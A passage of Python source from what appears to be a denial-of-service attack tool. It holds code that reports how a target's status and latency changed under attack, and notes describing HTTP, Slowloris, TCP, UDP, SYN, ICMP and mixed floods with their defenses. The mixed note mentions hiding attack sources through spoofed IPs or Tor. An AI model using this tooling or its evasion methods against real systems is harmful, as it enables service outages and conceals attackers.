                               f"max {report['max_latency']:.0f}ms over {report['samples']} probes).\n")
                tasks.log(jid, "    -> Status: DEGRADED (impact confirmed: latency grew "
                               "by orders of magnitude).\n")
                status = "DEGRADED"
            else:
                tasks.log(jid, f"[+] Latency stayed low (avg {lat:.0f}ms, "
                               f"max {report.get('max_latency', 0):.0f}ms, "
                               f"{report.get('samples', 0)} probes).\n")
                status = "UP"
        else:
            tasks.log(jid, "[+] Target stayed UP the whole time - it survived the attack.\n")
            status = "UP"
    else:
        down_at = report["first_down"] - started
        if report["down_seconds"]:
            total_down = sum(d for _, d in report["down_seconds"])
            recovered = "recovered" if report["recovered"] else "still DOWN"
            tasks.log(jid, f"[!] Target went DOWN at {down_at:.1f}s into the attack "
                           f"({recovered}, total down {total_down:.1f}s).\n")
            status = "DOWN" if not report["recovered"] else "DOWN then UP"
        else:
            tasks.log(jid, f"[!] Target briefly unreachable around {down_at:.1f}s.\n")
            status = "INTERMITTENT"
    if report.get("max_latency"):
        tasks.log(jid, f"[*] Latency impact: avg {report.get('avg_latency', 0):.0f}ms | "
                       f"p95 {report.get('p95_latency', 0):.0f}ms | "
                       f"max {report['max_latency']:.0f}ms\n")
    tasks.log(jid, "=" * 64 + "\n")
    tasks.log(jid, _EDUCATION.get(atk, "") + "\n")
    tasks.log(jid, "[!] Authorized use only - stop the moment this target is not yours.\n")
    tasks.step(jid, f"Attack finished. Target status: {status}.")


_EDUCATION = {
    "http": """EDUCATIONAL NOTES - HTTP FLOOD
-------------------------------
This is a LAYER-7 (application) attack. Each request looks like a normal
browser request, so firewalls that filter by port cannot block it. It works by
consuming the web server's CPU/connection pool with a huge volume of requests.
Defenses: rate limiting, WAF (blocks by behavior), CDN, more CPU, HTTP/2.""",
    "slowloris": """EDUCATIONAL NOTES - SLOWLORIS
-------------------------------
The classic DoS: we open many sockets, send only PART of the HTTP request
(no final blank line), and keep them open. The server waits forever for the
rest, exhausting its connection/socket limit so real visitors get nothing.
Defenses: shorter request timeouts, limits on connections per IP, mod_reqtimeout.""",
    "tcp": """EDUCATIONAL NOTES - TCP CONNECT FLOOD
-------------------------------
Full three-way handshakes are completed and then held open, filling the
server's session table (syn/established connections). Cheap for us, expensive
for the server. Defenses: connection caps, timeout tuning, syn cookies,
stateful firewalls.""",
    "udp": """EDUCATIONAL NOTES - UDP FLOOD
-------------------------------
UDP datagrams are blasted at the target (open or random ports). The server
spends resources processing each packet; no handshake means it cannot refuse
incoming traffic. Defenses: rate limit UDP, block unnecessary UDP ports,
amplification protection.""",
    "syn": """EDUCATIONAL NOTES - TCP SYN FLOOD
-------------------------------
A half-open attack: SYN packets (connection requests) are sent but the final
ACK never comes. The server reserves resources for each half-open connection
until it has none left (source-IP spoofing hides who is really attacking).
Defenses: SYN cookies, synproxy, rate limiting new connections.""",
    "icmp": """EDUCATIONAL NOTES - ICMP FLOOD
-------------------------------
A ping flood: ICMP echo requests overwhelm the target, forcing the kernel to
spend cycles answering (or a firewall to inspect) each one. Low bandwidth cost,
can saturate links. Defenses: drop/rate-limit ICMP, ingress filtering.""",
    "mixed": """EDUCATIONAL NOTES - MIXED (DDoS)
------------------------------
A real DDoS usually hits many layers at once (application + connection pool +
network), from many machines. This run can also spawn multiple "background
terminals", each attacking as its own source: with a sticky spoofed IP per
terminal, or routed through Tor exit nodes. Defenses:
CDN + WAF + DDoS protection + monitoring + an incident plan.""",
}